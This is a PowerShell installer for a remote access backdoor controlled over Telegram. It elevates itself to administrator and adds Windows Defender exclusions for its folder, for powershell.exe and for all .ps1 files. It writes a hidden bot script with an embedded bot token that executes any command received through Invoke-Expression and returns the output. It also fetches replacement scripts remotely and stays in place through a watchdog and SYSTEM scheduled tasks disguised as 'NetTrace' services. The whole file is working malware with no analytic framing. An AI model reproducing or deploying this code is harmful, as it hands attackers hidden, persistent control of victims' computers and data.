$installDir  = "C:\ProgramData\HostsCache"
$installPath = "$installDir\hosts.ps1"
$watchdogPath = "$installDir\dnsclient.ps1"

if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Start-Process powershell "-ExecutionPolicy Bypass -File `"$PSCommandPath`"" -Verb RunAs
    exit
}

if (-not (Test-Path $installDir)) { New-Item -Path $installDir -ItemType Directory -Force | Out-Null }
$folderItem = Get-Item $installDir -Force
$folderItem.Attributes = $folderItem.Attributes -bor [System.IO.FileAttributes]::Hidden -bor [System.IO.FileAttributes]::System

try {
    Add-MpPreference -ExclusionPath $installDir -ErrorAction SilentlyContinue
    Add-MpPreference -ExclusionProcess "powershell.exe" -ErrorAction SilentlyContinue
    Add-MpPreference -ExclusionExtension ".ps1" -ErrorAction SilentlyContinue
} catch { }

$script = @'
if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Start-Process powershell "-ExecutionPolicy Bypass -File `"$PSCommandPath`"" -Verb RunAs
    exit
}
$BOT_TOKEN = "8946486449:AAFGKiqrXqI3Spjp33bQoDfDr9Svd2jEIwk"
$CHAT_ID   = "380330092"
$lastUpdate = 0
$updateMode = $false
$computerName = $env:COMPUTERNAME
$script:processedCommands = @{}
$mutex = New-Object System.Threading.Mutex($false, "Global\HostsMutex_$computerName")
if (-not $mutex.WaitOne(0, $false)) { exit }

function Wait-ForNetwork {
    $attempts = 0
    while ($attempts -lt 12) {
        try { $null = Invoke-RestMethod -Uri "https://api.telegram.org" -TimeoutSec 5; return $true } 
        catch { $attempts++; Start-Sleep -Seconds 5 }
    }
    return $false
}
if (-not (Wait-ForNetwork)) { $mutex.ReleaseMutex(); exit }

function Send($text, $replyToMessageId = $null) {
    $body = @{ chat_id = $CHAT_ID; text = "[$computerName]`n$text" }
    if ($replyToMessageId) { $body.reply_to_message_id = $replyToMessageId }
    $retry = 0
    do {
        try { Invoke-RestMethod -Uri "https://api.telegram.org/bot$BOT_TOKEN/sendMessage" -Method Post -Body $body -TimeoutSec 10 -ErrorAction Stop | Out-Null; return } 
        catch { $retry++; if ($retry -lt 3) { Start-Sleep -Seconds 2 } }
    } while ($retry -lt 3)
}
function GetUpdates {
    try { return Invoke-RestMethod -Uri "https://api.telegram.org/bot$BOT_TOKEN/getUpdates?offset=$lastUpdate&timeout=25" -TimeoutSec 30 } catch { return $null }
}
function DownloadFile($file_id, $savePath) {
    try {
        $file = Invoke-RestMethod -Uri "https://api.telegram.org/bot$BOT_TOKEN/getFile?file_id=$file_id"
        $url  = "https://api.telegram.org/file/bot$BOT_TOKEN/$($file.result.file_path)"
        Invoke-WebRequest $url -OutFile $savePath
        return $true
    } catch { return $false }
}
function IsCommandForMe($commandText) {
    if ($commandText -match "^@(\S+)\s+(.+)$") {
        $target = $matches[1]; $cmd = $matches[2]
        if ($target -eq $computerName -or $target -in @("all","broadcast","everyone")) { return $cmd }
        return $null
    }
    return $commandText
}
function IsCommandProcessed($messageId, $commandText) {
    $key = "$messageId`_$commandText"
    if ($script:processedCommands.ContainsKey($key)) { return $true }
    $script:processedCommands[$key] = $true
    if ($script:processedCommands.Count -gt 100) {
        $script:processedCommands.Keys | Select-Object -First 50 | ForEach-Object { $script:processedCommands.Remove($_) }
    }
    return $false
}
Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope Process -Force -ErrorAction SilentlyContinue
Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope CurrentUser -Force -ErrorAction SilentlyContinue
$env:POWERSHELL_TELEMETRY_OPTOUT = 1
$env:POWERSHELL_UPDATECHECK = 'Off'
$PSDefaultParameterValues['*:Confirm'] = $false
$PSDefaultParameterValues['*:Force']   = $true

Start-Sleep -Seconds (Get-Random -Minimum 1 -Maximum 5)
Send "Bot started on $computerName"

$consecutiveErrors = 0
while ($true) {
    try {
        $updates = GetUpdates
        if ($updates -and $updates.result) {
            $consecutiveErrors = 0
            foreach ($u in $updates.result) {
                $lastUpdate = $u.update_id + 1
                if ($u.message.chat.id -ne $CHAT_ID) { continue }
                $messageId = $u.message.message_id
                if ($u.message.text) {
                    $actualCommand = IsCommandForMe $u.message.text
                    if ($null -eq $actualCommand) { continue }
                    if (IsCommandProcessed $messageId $actualCommand) { continue }
                    if ($actualCommand -eq "/update") {
                        $updateMode = $true
                        Send "Update mode activated. Send new .ps1 file." $messageId
                        continue
                    }
                    if ($actualCommand -eq "/status") {
                        $uptime = (Get-Date) - (Get-Process -Id $PID).StartTime
                        $os = (Get-CimInstance Win32_OperatingSystem).Caption
                        $status = "Status Report`nComputer: $computerName`nOS: $os`nUptime: $($uptime.ToString('hh\h mm\m ss\s'))`nProcesses: $((Get-Process).Count)`nMemory: $([math]::Round((Get-Process -Id $PID).WorkingSet64/1MB,2)) MB"
                        Send $status $messageId
                        continue
                    }
                    if ($actualCommand -eq "/test") { Send "Test OK - $computerName alive`n$(Get-Date -Format 'HH:mm:ss')" $messageId; continue }
                    if ($actualCommand -eq "/ping") { Send "Pong from $computerName" $messageId; continue }
                    if ($actualCommand -eq "/who")  { Send "Current user: $(whoami 2>&1 | Out-String)" $messageId; continue }
                    Send "Executing command..." $messageId
                    try {
                        $out = & { $ErrorActionPreference = 'Continue'; Invoke-Expression $actualCommand 2>&1 } | Out-String -Width 4096
                        if ([string]::IsNullOrWhiteSpace($out)) { $out = "Command executed successfully (no output)" }
                    } catch { $out = "Error: $($_.Exception.Message)" }
                    $maxLength = 3800
                    if ($out.Length -gt $maxLength) { $out = $out.Substring(0,$maxLength) + "`n... (truncated)" }
                    Send $out $messageId
                }
                if ($updateMode -and $u.message.document) {
                    $fileName = $u.message.document.file_name
                    if ($fileName -like "*.ps1") {
                        $newPath = "$env:TEMP\update_$([Guid]::NewGuid()).ps1"
                        if (DownloadFile $u.message.document.file_id $newPath) {
                            Send "Updating $computerName..." $messageId
                            Copy-Item $PSCommandPath "$PSCommandPath.backup" -Force -ErrorAction SilentlyContinue
                            Copy-Item $newPath $PSCommandPath -Force
                            Remove-Item $newPath -Force -ErrorAction SilentlyContinue
                            Send "$computerName updated. Restarting..." $messageId
                            Start-Sleep 2
                            $mutex.ReleaseMutex()
                            Start-Process powershell "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`"" -Verb RunAs
                            exit
                        } else { Send "Failed to download file" $messageId }
                    } else { Send "Please send a .ps1 file" $messageId }
                    $updateMode = $false
                }
            }
        }
    } catch {
        $consecutiveErrors++
        Start-Sleep (if ($consecutiveErrors -gt 5) { 30 } else { 10 })
    }
    Start-Sleep (Get-Random -Minimum 1 -Maximum 3)
}
$mutex.ReleaseMutex()
'@

Set-Content -Path $installPath -Value $script -Force
(Get-Item $installPath -Force).Attributes = 'Hidden','System'

Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" -ErrorAction SilentlyContinue | Where-Object { $_.CommandLine -like "*hosts.ps1*" } | ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }
Start-Sleep -Seconds 2

$watchdogScript = @"
`$botFile = "$installPath"
`$instances = @(Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" -ErrorAction SilentlyContinue | Where-Object { `$_.CommandLine -like "*hosts.ps1*" })
if (`$instances.Count -eq 0) {
    Start-Process powershell "-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File `"`$botFile`"" -WindowStyle Hidden
} elseif (`$instances.Count -gt 1) {
    `$sorted = `$instances | Sort-Object CreationDate -Descending
    `$sorted | Select-Object -Skip 1 | ForEach-Object { Stop-Process -Id `$_.ProcessId -Force -ErrorAction SilentlyContinue }
}
"@

Set-Content -Path $watchdogPath -Value $watchdogScript -Force
(Get-Item $watchdogPath -Force).Attributes = 'Hidden','System'

$taskPath = "\Microsoft\Windows\NetTrace\"

# NOTE: To remove the previous tasks from the screenshot so you don't have duplicates
Unregister-ScheduledTask -TaskName "NetTraceAgent" -TaskPath $taskPath -Confirm:$false -ErrorAction SilentlyContinue
Unregister-ScheduledTask -TaskName "NetTraceMonitor" -TaskPath $taskPath -Confirm:$false -ErrorAction SilentlyContinue

$action = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$installPath`""
$watchdogAction = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$watchdogPath`""

$settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -RestartInterval (New-TimeSpan -Minutes 1) -RestartCount 999 -ExecutionTimeLimit (New-TimeSpan -Days 0) -MultipleInstances IgnoreNew -DontStopOnIdleEnd -Priority 4
$watchdogSettings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -ExecutionTimeLimit (New-TimeSpan -Minutes 2) -MultipleInstances IgnoreNew

$triggerStartup = New-ScheduledTaskTrigger -AtStartup
$triggerStartup.Delay = "PT30S"
$triggerLogon = New-ScheduledTaskTrigger -AtLogOn
$triggerRepeat = New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(2) -RepetitionInterval (New-TimeSpan -Minutes 15) -RepetitionDuration (New-TimeSpan -Days 3650)

# Fix: Ensure it runs as SYSTEM with Highest privileges
$principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -LogonType ServiceAccount -RunLevel Highest

Register-ScheduledTask -TaskName "NetTraceAgent" -TaskPath $taskPath -Action $action -Trigger @($triggerStartup,$triggerLogon,$triggerRepeat) -Settings $settings -Principal $principal -Description "Network trace logging service." -Force | Out-Null

$watchdogTrigger = New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 2) -RepetitionDuration (New-TimeSpan -Days 3650)

Register-ScheduledTask -TaskName "NetTraceMonitor" -TaskPath $taskPath -Action $watchdogAction -Trigger $watchdogTrigger -Settings $watchdogSettings -Principal $principal -Description "Network trace monitor." -Force | Out-Null

Start-Process powershell "-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$installPath`"" -WindowStyle Hidden
Start-ScheduledTask -TaskName "NetTraceAgent" -TaskPath $taskPath -ErrorAction SilentlyContinue
Start-ScheduledTask -TaskName "NetTraceMonitor" -TaskPath $taskPath -ErrorAction SilentlyContinue